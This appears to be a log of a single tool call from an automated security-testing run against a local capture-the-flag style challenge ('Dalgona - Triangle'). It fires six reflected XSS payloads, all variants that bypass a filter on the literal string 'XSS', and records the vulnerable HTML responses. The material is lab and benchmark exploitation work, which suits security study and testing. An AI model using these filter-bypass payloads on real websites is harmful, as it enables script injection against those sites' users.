# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: xss_no_literal_xss_bypass
- **Call ID**: 3EfL6DVt2GjFBfnxPsrXqc6crpu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32865
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22alert('%26%2388%3B%26%2383%3B%26%2383%3B')%22%3E
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(String.fromCharCode(88%2C83%2C83))%3E
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('%5Cu0058%5Cu0053%5Cu0053')%3E
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('%5Cx58%5Cx53%5Cx53')%3E
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E
    /page?name=%22%3E%3Cbody%20onload%3Dalert(String.fromCharCode(88%2C83%2C83))%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [6/6] /page?name=%22%3E%3Cbody%20onload%3Dalert(String.fromCharCode(88%2C83%2C83))%3E -> Status: 200, Size: 952 bytes
[info] [1/6] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22alert('%26%2388%3B%26%2383%3B%26%2383%3B')%22%3E -> Status: 200, Size: 948 bytes
[info] [5/6] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E -> Status: 200, Size: 937 bytes
[info] [2/6] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(String.fromCharCode(88%2C83%2C83))%3E -> Status: 200, Size: 958 bytes
[info] [4/6] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('%5Cx58%5Cx53%5Cx53')%3E -> Status: 200, Size: 943 bytes
[info] [3/6] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('%5Cu0058%5Cu0053%5Cu0053')%3E -> Status: 200, Size: 949 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1524732071.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #6 ---
Path: /page?name=%22%3E%3Cbody%20onload%3Dalert(String.fromCharCode(88%2C83%2C83))%3E
Status: 200
Size: 952 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:15:00 GMT
Content-Length: 952


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><body onload=alert(String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22alert('%26%2388%3B%26%2383%3B%26%2383%3B')%22%3E
Status: 200
Size: 948 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:15:00 GMT
Content-Length: 948


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror="alert('&#88;&#83;&#83;')">">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E
Status: 200
Size: 937 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:15:00 GMT
Content-Length: 937


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert('X'+'SS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(String.fromCharCode(88%2C83%2C83))%3E
Status: 200
Size: 958 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:15:00 GMT
Content-Length: 958


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert(String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('%5Cx58%5Cx53%5Cx53')%3E
Status: 200
Size: 943 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:15:00 GMT
Content-Length: 943


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert('\x58\x53\x53')>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('%5Cu0058%5Cu0053%5Cu0053')%3E
Status: 200
Size: 949 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:15:00 GMT
Content-Length: 949


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert('\u0058\u0053\u0053')>">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 6      /page?name=%22%3E%3Cbody%20onload%3Dalert(Str...   200      952       
[info] 1      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      948       
[info] 5      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      937       
[info] 2      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      958       
[info] 4      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      943       
[info] 3      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      949       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
